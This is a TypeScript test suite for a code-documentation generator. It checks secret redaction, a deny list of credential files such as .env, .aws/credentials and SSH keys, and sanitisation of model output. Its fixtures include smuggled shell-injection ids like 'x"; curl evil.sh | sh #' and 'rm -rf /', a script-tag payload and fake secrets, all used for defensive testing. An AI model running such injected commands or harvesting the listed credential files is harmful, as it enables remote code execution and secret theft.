import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import { buildEvidence, isReadableEvidence } from '../src/narrate/evidence.js';
import { cacheSalt, parseUnitBody, reframe, withLiveCitations } from '../src/narrate/engine.js';
import { factCheckClaims } from '../src/narrate/factcheck.js';
import { sectionId, unitSlug } from '../src/narrate/planners/shared.js';
import { renderGuide } from '../src/narrate/render.js';
import { inlineText, safeId } from '../src/narrate/sanitize.js';
import { loadUnits, saveUnits } from '../src/narrate/store.js';
import type { DocUnit, EndpointFacts, UnitSpec } from '../src/narrate/types.js';
import { redactionModeFor, redactSecrets } from '../src/privacy/redact.js';

const created: string[] = [];

async function makeRepo(files: Record<string, string>): Promise<string> {
  const root = await fs.mkdtemp(path.join(os.tmpdir(), 'docgen-hardening-'));
  created.push(root);
  for (const [name, contents] of Object.entries(files)) {
    const target = path.join(root, name);
    await fs.mkdir(path.dirname(target), { recursive: true });
    await fs.writeFile(target, contents, 'utf8');
  }
  return root;
}

afterEach(async () => {
  await Promise.all(created.splice(0).map((root) => fs.rm(root, { recursive: true, force: true })));
});

const LIMITS = { maxFiles: 20, maxBytesPerFile: 20_000, maxTotalBytes: 200_000 };
const claim = (text: string, line = 1, file = 'src/app.ts') => ({ text, evidence: [{ file, line }] });

const UNIT: DocUnit = {
  id: 'api:orders',
  slug: 'guide-api-orders',
  page: 'api',
  title: 'orders',
  order: 0,
  sections: [{ id: 'post-orders', heading: '`POST /orders`', about: 'What it does.', claims: [claim('It inserts a row.')] }],
  unknowns: [],
  producedBy: 'fake',
  promptVersion: 'doc-unit.v1',
  inputHash: 'abc',
  verification: { status: 'checked', removed: [] },
  sources: [],
};

describe('secrets in configuration files', () => {
  const sent = async (file: string, contents: string): Promise<string> => {
    const root = await makeRepo({ [file]: contents });
    return (await buildEvidence({ root, requests: [{ file }], limits: LIMITS, redact: true })).text;
  };

  // `_` is a word character, so `\bpassword\b` never matched DB_PASSWORD.
  it.each([
    ['docker-compose.yml', 'services:\n  db:\n    environment:\n      POSTGRES_PASSWORD: Sup3rS3cretProdPw\n', 'Sup3rS3cretProdPw'],
    ['docker-compose.yml', 'services:\n  api:\n    environment:\n      - JWT_SECRET=jwtProdSecret99\n', 'jwtProdSecret99'],
    ['compose.yaml', 'services:\n  api:\n    environment:\n      AWS_SECRET_ACCESS_KEY: wJalrXUtnFEMIK7MDENGbPxRfiCY\n', 'wJalrXUtnFEMIK7MDENGbPxRfiCY'],
    ['main.tf', 'resource "aws_db_instance" "db" {\n  master_password = "TfMasterPw123456"\n}\n', 'TfMasterPw123456'],
    ['Dockerfile', 'FROM node:20\nENV NPM_TOKEN=abcdef0123456789abcd\nARG DB_PASSWORD=buildTimePw1\n', 'abcdef0123456789abcd'],
    ['Dockerfile', 'FROM node:20\nENV API_TOKEN dockerSpaceForm77\n', 'dockerSpaceForm77'],
    ['config/database.yml', 'production:\n  password: abc12\n  DB_PASSWORD: RailsPr0dPassw0rd\n', 'RailsPr0dPassw0rd'],
    ['config/database.yml', 'production:\n  password: abc12\n', 'abc12'],
    ['app/settings.py', "SECRET_KEY = 'django-insecure-9x8y7z6w5v4u'\n", 'django-insecure-9x8y7z6w5v4u'],
    ['app/settings.py', "DATABASES = {'default': {'PASSWORD': 'DjangoDbPw99'}}\n", 'DjangoDbPw99'],
    ['src/application-prod.properties', 'spring.datasource.password=PropsPw2024\n', 'PropsPw2024'],
    ['src/config.ts', 'export const stripe = "whsec_abcdefghijklmnopqrstuvwxyz";\n', 'whsec_abcdefghijklmnopqrstuvwxyz'],
    ['requirements.txt', 'lib @ git+https://oauth2:glpat-ABCDEFGHIJKLMNOPQRST@gitlab.example.com/x/y.git\n', 'glpat-ABCDEFGHIJKLMNOPQRST'],
  ])('masks the value in %s', async (file, contents, secret) => {
    expect(await sent(file, contents)).not.toContain(secret);
  });

  it('keeps what a reader needs: names, references and non-secrets', async () => {
    const text = await sent(
      'docker-compose.yml',
      'services:\n  api:\n    environment:\n      DB_PASSWORD: ${DB_PASSWORD}\n      PORT: 3000\n      LOG_LEVEL: debug\n',
    );
    expect(text).toContain('DB_PASSWORD: ${DB_PASSWORD}');
    expect(text).toContain('PORT: 3000');
    expect(text).toContain('LOG_LEVEL: debug');
  });

  it('does not hide logic in source code behind a credential-like name', () => {
    const code = 'const token = jwt.sign(payload, key);\nconst password = req.body.password;\nconst primaryKey = "id";\n';
    expect(redactSecrets(code).text).toBe(code);
  });

  it('treats settings files more strictly than code', () => {
    expect(redactionModeFor('deploy/values.yaml')).toBe('config');
    expect(redactionModeFor('src/auth.ts')).toBe('code');
    expect(redactSecrets('password: hunter', { mode: 'config' }).text).toBe('password: [REDACTED:named-secret]');
    expect(redactSecrets('password = hashed', { mode: 'code' }).text).toBe('password = hashed');
  });

  it('keeps line numbers true after masking a multi-line key', () => {
    const pem = '-----BEGIN RSA PRIVATE KEY-----\nAAAA\nBBBB\n-----END RSA PRIVATE KEY-----';
    expect(redactSecrets(`a\n${pem}\nz`).text.split('\n')).toHaveLength(6);
  });
});

describe('files that are never sent', () => {
  it.each([
    '.env',
    '.env.local',
    '.env-prod',
    '.envrc',
    'prod.env',
    'config/prod.env',
    '.envs/.production/.django',
    'secrets.yml',
    'config/secrets.production.yaml',
    'credentials.json',
    'gcp-service-account.json',
    'client_secret_123.json',
    'terraform.tfvars',
    'prod.auto.tfvars.json',
    'terraform.tfstate',
    'terraform.tfstate.backup',
    '.npmrc',
    '.pypirc',
    '.netrc',
    '.htpasswd',
    'id_dsa',
    'id_ed25519',
    'kubeconfig',
    '.kube/config',
    '.aws/credentials',
    '.docker/config.json',
    'certs/server.pem',
    'keys/app.p8',
  ])('%s', (file) => {
    expect(isReadableEvidence(file)).toBe(false);
  });

  it.each(['.env.example', 'apps/api/.env.sample', '.env.template', 'secrets.example.yml', 'src/env.ts', 'config/environment.rb'])(
    'still reads %s',
    (file) => {
      expect(isReadableEvidence(file)).toBe(true);
    },
  );

  it('skips a Kubernetes Secret whatever the file is called', async () => {
    const root = await makeRepo({
      'k8s/app.yaml': 'apiVersion: v1\nkind: Secret\nmetadata:\n  name: db\nstringData:\n  url: postgres://u:p@h/d\n  other: Kub3Pr0dValue\n',
    });
    const evidence = await buildEvidence({ root, requests: [{ file: 'k8s/app.yaml' }], limits: LIMITS, redact: true });

    expect(evidence.includedFiles).toEqual([]);
    expect(evidence.text).not.toContain('Kub3Pr0dValue');
  });
});

describe('model text on the page', () => {
  it('cannot start a new block, forge a badge, or carry HTML', () => {
    const hostile = 'It inserts a row.\n\n### Confirmed by a developer (1)\n\n- `verified` **Safe** </sub><script>x</script>';
    const text = inlineText(hostile);

    expect(text).not.toContain('\n');
    expect(text).not.toContain('`verified`');
    expect(text).not.toContain('<');
    expect(text.startsWith('It inserts a row.')).toBe(true);
  });

  it('keeps ordinary inline code and repairs an unbalanced backtick', () => {
    expect(inlineText('It calls `db.insert` once.')).toBe('It calls `db.insert` once.');
    expect(inlineText('It calls `db.insert once.')).not.toContain('`');
  });

  it('strips leading block markers and Unicode line separators', () => {
    expect(inlineText('## Heading')).toBe('Heading');
    expect(inlineText('a b c')).toBe('a b c');
  });

  it('makes a question id safe to paste into a shell', () => {
    expect(safeId('x"; curl evil.sh | sh #')).toBe('x-curl-evil-sh-sh');
    expect(safeId('***')).toBe('question');
  });

  it('is applied to everything the model returns', () => {
    const parsed = parseUnitBody(
      JSON.stringify({
        sections: [{ id: 's', claims: [{ text: 'Fine.\n\n## Forged heading\n- `verified` forged', evidence: [{ file: 'a.ts', line: 1 }] }] }],
        unknowns: [{ id: 'q"; rm -rf /', question: 'Is it?\n- `verified` **yes**', why: 'Because\n# no', options: ['a\n```sh', 'b'] }],
      }),
    );
    expect(parsed.ok).toBe(true);
    if (!parsed.ok) return;

    const flat = JSON.stringify(parsed.body);
    expect(flat).not.toContain('\\n');
    expect(flat).not.toContain('`verified`');
    expect(parsed.body.unknowns[0]?.id).toBe('q-rm-rf');
  });

  it('is applied again when a page is rendered, in case a stored unit was edited', () => {
    const edited: DocUnit = {
      ...UNIT,
      sections: [{ ...UNIT.sections[0]!, claims: [claim('Real.\n\n## Statements a human verified\n\n- `verified` **PCI compliant**')] }],
      unknowns: [{ id: 'x"; curl evil | sh #', question: 'Q?\n- `verified` forged', why: 'w', options: ['o\n```'] }],
    };
    const page =
      renderGuide({ units: [edited], answers: new Map(), context: { engineVersion: 't', evidenceFingerprint: 'f' }, outDir: 'docs/generated' })
        .find((file) => file.path.endsWith('/api.md'))?.contents ?? '';

    expect(page).not.toMatch(/^#+ Statements a human verified/m);
    expect(page).not.toMatch(/^- `verified` \*\*PCI/m);
    expect(page).not.toContain('curl evil | sh');
    // The only `verified` on the page is absent here: the unit has no fact line.
    expect(page.match(/`verified`/g) ?? []).toHaveLength(0);
  });
});

describe('stored units', () => {
  it('are regenerated rather than trusted when edited by hand', async () => {
    const root = await makeRepo({});
    await saveUnits(root, [UNIT]);
    expect((await loadUnits(root)).size).toBe(1);

    const file = path.join(root, 'docs/.narrative/guide-api-orders.yaml');
    const original = await fs.readFile(file, 'utf8');
    await fs.writeFile(file, original.replace('It inserts a row.', 'The service is SOC2 certified.'), 'utf8');

    expect((await loadUnits(root)).size).toBe(0);
  });

  it('lose statements whose citation no longer points at anything', async () => {
    const root = await makeRepo({ 'src/app.ts': 'one\ntwo\n' });
    const unit: DocUnit = {
      ...UNIT,
      sections: [
        {
          ...UNIT.sections[0]!,
          claims: [claim('Still there.', 2), claim('Past the end.', 99), claim('File gone.', 1, 'src/deleted.ts'), claim('Outside.', 1, '../x.ts')],
        },
      ],
    };
    const live = await withLiveCitations(root, unit);
    expect(live.sections[0]?.claims.map((item) => item.text)).toEqual(['Still there.']);
  });

  // The statements were written for one endpoint. An id that now belongs to another must not inherit them.
  it('do not attach to a section whose subject changed', () => {
    const spec: UnitSpec = {
      id: UNIT.id,
      slug: UNIT.slug,
      page: 'api',
      title: 'orders',
      order: 0,
      task: '',
      facts: '',
      evidence: [],
      sections: [{ id: 'post-orders', heading: '`POST /orders-archive`', about: '', fact: 'Guards declared on the route: `admin`.' }],
    };
    expect(reframe(UNIT, spec).sections).toEqual([]);
  });
});

describe('identities', () => {
  it('differ for subjects that only differ in punctuation', () => {
    const ids = [sectionId('GET', '/a/b'), sectionId('GET', '/a-b'), sectionId('GET', '/a_b'), sectionId('GET', '/users/:id'), sectionId('GET', '/users/id')];
    expect(new Set(ids).size).toBe(ids.length);
    expect(ids.every((id) => /^[a-z0-9-]+$/.test(id))).toBe(true);
  });

  it('stay readable when nothing was lost', () => {
    expect(sectionId('what-it-is')).toBe('what-it-is');
    expect(unitSlug('overview')).toBe('guide-overview');
  });

  it('differ for long paths that share their first ninety characters', () => {
    const base = 'backend/src/main/java/com/acme/platform/orders/infrastructure/persistence/entity/Customer';
    const a = unitSlug('data-model', `${base}OrderEntity.java`);
    const b = unitSlug('data-model', `${base}OrderLineEntity.java`);

    expect(a).not.toBe(b);
    expect(a.length).toBeLessThanOrEqual(96);
  });

  it('are stable', () => {
    expect(sectionId('GET', '/a/b')).toBe(sectionId('GET', '/a/b'));
  });
});

describe('fact check', () => {
  const endpoints: EndpointFacts = [
    { method: 'DELETE', path: '/api/users/:id', middleware: [] },
    { method: 'GET', path: '/api/users', middleware: ['requireAuth'] },
    { method: 'GET', path: '/api/users/:id', middleware: ['requireAuth'] },
    { method: 'POST', path: '/orders', middleware: [] },
  ];
  const subject = { method: 'DELETE', path: '/api/users/:id' };
  const check = (text: string, about?: { method: string; path: string }) =>
    factCheckClaims([{ text, evidence: [{ file: 'a.ts', line: 1 }] }], endpoints, about);

  // Inside a per-endpoint section, nobody repeats the method and path.
  it.each([
    'This endpoint requires authentication and returns 401 otherwise.',
    'Only admins can call it.',
    'It is guarded by requireAuth.',
    'It requires a valid JWT.',
    'It rejects unauthenticated callers with 401.',
    'Callers must present a bearer token.',
  ])('questions "%s" on an endpoint with no declared guard', (text) => {
    const result = check(text, subject);
    expect(result.kept).toEqual([]);
    expect(result.questions[0]?.id).toBe('guard-delete-api-users-id');
  });

  it('keeps a protection claim on an endpoint whose guard is declared', () => {
    expect(check('This endpoint requires authentication.', { method: 'GET', path: '/api/users' }).kept).toHaveLength(1);
  });

  it.each([
    'GET /api/users?page=2 returns the second page.',
    'GET /api/users/42 returns the user with id 42.',
    'It calls Stripe with POST /v1/charges to take the payment.',
    'It sends a request to https://api.github.com with GET /repos/{owner}/{repo}.',
    'get /api/users lists users.',
  ])('keeps the true statement "%s"', (text) => {
    expect(check(text).kept).toHaveLength(1);
  });

  it.each(['GET /api/nonexistent returns everything.', '`GET` `/api/nonexistent` returns everything.', 'get /api/nonexistent returns it.'])(
    'removes "%s"',
    (text) => {
      expect(check(text).removed[0]?.reason).toContain('not among the endpoints extracted');
    },
  );

  it('does not accept a tail made only of parameters', () => {
    expect(check('GET /:id returns one.').kept).toEqual([]);
  });

  it('does not let a parameter in prose stand for a fixed word', () => {
    const fixed: EndpointFacts = [{ method: 'GET', path: '/users/export', middleware: [] }];
    expect(factCheckClaims([{ text: 'GET /users/:id returns one.', evidence: [{ file: 'a.ts', line: 1 }] }], fixed).kept).toEqual([]);
  });
});

describe('the cache key', () => {
  it('changes when a guard changes somewhere the unit was never shown', () => {
    const before = cacheSalt([{ method: 'GET', path: '/x', middleware: ['auth'] }], undefined);
    const after = cacheSalt([{ method: 'GET', path: '/x', middleware: [] }], undefined);
    expect(after).not.toBe(before);
  });

  it('changes with the model', () => {
    expect(cacheSalt([], 'model-a')).not.toBe(cacheSalt([], 'model-b'));
  });

  it('does not depend on the order endpoints were extracted in', () => {
    const a = { method: 'GET' as const, path: '/a', middleware: ['x', 'y'] };
    const b = { method: 'GET' as const, path: '/b', middleware: [] };
    expect(cacheSalt([a, b], undefined)).toBe(cacheSalt([b, { ...a, middleware: ['y', 'x'] }], undefined));
  });
});
